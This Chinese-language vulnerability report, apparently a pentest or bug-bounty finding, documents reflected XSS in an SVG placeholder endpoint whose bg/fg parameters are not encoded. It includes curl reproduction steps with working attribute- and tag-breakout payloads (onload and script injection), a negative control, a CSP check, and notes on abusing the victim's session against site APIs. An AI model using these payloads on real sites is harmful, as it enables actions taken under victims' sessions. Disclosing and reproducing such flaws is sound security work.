# SVG 占位图端点 bg/fg 参数属性突破 → 同源脚本执行（反射型）

## 一、一句话结论

`GET /api/placeholder` 的 `bg` / `fg` 查询参数被**原样拼进** SVG 的 `fill="#…"` 属性，
不做任何 HTML 实体编码：
- 用 `"` 可闭合属性 → 注入 `onload=` 等事件属性；
- 用 `"/>` 可闭合标签 → 注入完整 `<script>`。

响应 `content-type: image/svg+xml` 且站点**无 CSP**，直接打开构造 URL 即在目标域名同源执行任意 JS。
同端点的 `text` 参数**有**实体编码 ⇒ 这是针对性遗漏，不是整站无编码策略（阴性对照干净）。

## 二、前置条件

1. 无需认证（零凭据即可触发）。
2. 受害者在目标站点会话内**直接打开**构造 URL（以 `<img src>` 嵌入时 SVG 内的脚本不执行）。
3. 客户端用 `--data-urlencode` 传参，避免 payload 被 shell 或客户端截断。

## 三、复现（四步，含阴性对照）

```bash
T=https://<target>

# 0) 基线：确认参数被原样拼进 fill="#..."
curl -sk -G --data-urlencode 'bg=ff4655' --data-urlencode 'fg=ffffff' \
  --data-urlencode 'text=Hello' "$T/api/placeholder" -D- | head -30
# → 200, content-type: image/svg+xml
#   <rect width="460" height="215" fill="#ff4655" rx="8"/>...

# 1) 属性突破（fg）：引号被闭合 → 注入独立事件属性
curl -sk -G --data-urlencode 'bg=000' \
  --data-urlencode 'fg=x" onload="alert(1)' \
  --data-urlencode 'text=t' "$T/api/placeholder"
# → 响应同时出现：fill="#x"  与  onload="alert(1)"

# 2) 标签突破（bg）：注入完整 script 标签
curl -sk -G \
  --data-urlencode 'bg=ff4655"/><script>alert(document.domain)</script><rect fill="#ff' \
  --data-urlencode 'fg=ffffff' --data-urlencode 'text=t' "$T/api/placeholder"
# → HTTP/1.1 200  content-type: image/svg+xml
#   <rect width="460" height="215" fill="#ff4655"/><script>alert(document.domain)</script><rect fill="ff" rx="8"/>

# 3) 阴性对照：同端点 text 参数应被实体编码
curl -sk -G --data-urlencode 'bg=ff4655' --data-urlencode 'fg=ffffff' \
  --data-urlencode 'text=</text><script>alert(1)</script>' "$T/api/placeholder"
# → &lt;/text&gt;&lt;script&gt;alert(1)&lt;/script&gt;   （已转义）

# 4) 确认无 CSP
curl -sk -G --data-urlencode 'bg=ff4655' --data-urlencode 'fg=ffffff' \
  -D- -o /dev/null "$T/api/placeholder" | grep -i 'content-type\|content-security\|nosniff'
# → content-type: image/svg+xml
#   x-content-type-options: nosniff
#   （无 Content-Security-Policy）
```

## 四、判据

| 观测 | 含义 |
|---|---|
| 基线 `fill="#ff4655"` | 参数直接进入属性上下文，未编码 |
| `fill="#x"` + `onload="alert(1)"` 两个独立属性 | 引号闭合成功（属性注入成立） |
| `<script>…</script>` 原样出现在响应体 | 标签突破成功（可执行 JS） |
| 同端点 `text` 参数返回 `&lt;script&gt;` | 阴性对照成立：只有 bg/fg 漏编码 |
| 响应头无 `Content-Security-Policy` | 脚本不会被 CSP 阻断 |
| `content-type: image/svg+xml` | 浏览器按 XML 文档解析，脚本可执行 |

## 五、影响与边界（如实标注）

- 脚本在**目标站点同源**执行，可直接以受害者会话调用 `/api/users/me`、`/api/orders`、
  `/api/messages`、`/api/seller-upgrade` 等接口并读取响应。
- `__Secure-next-auth.session-token` 为 HttpOnly ⇒ `document.cookie` 拿不到 session，
  但同源脚本可代受害者发起**全部带凭据请求**（改资料、下单、发消息、读订单/交付数据）。
- **限制**：以 `<img src>` 形式嵌入时 SVG 内脚本不执行；利用需诱导受害者直接打开该 URL
  （反射型、需交互）⇒ 定 medium。
- 若后续证明卖家可自定义 `listing.images` 且存在 `<object>/<embed>`/直接链接入口，
  可升级为存储型。
- 该端点被业务正常引用（`/api/listings` 的 `images` 字段就是这个 URL），
  打开链接不突兀，社会工程成本低。

## 六、失败时的常见原因

1. 端点已加白名单（正则只允许 3/6 位 hex）→ 注入串被拒或返回 400。
2. 响应头出现 `Content-Security-Policy: default-src 'none'` → 脚本被阻断，降级为纯注入。
3. 未用 `--data-urlencode` → payload 中的 `"`、`/>`、`<` 被 shell 吞掉
   或被客户端编码成 `%22` 后服务端又做了一次 decode 处理 → 看不到闭合效果。
4. 目标前置 CDN 缓存了旧版本响应 → 加随机参数 `&cb=$(date +%s)` 破缓存再测。
5. 用浏览器打开但被当成图片渲染到 `<img>` 里 → 换地址栏直接访问。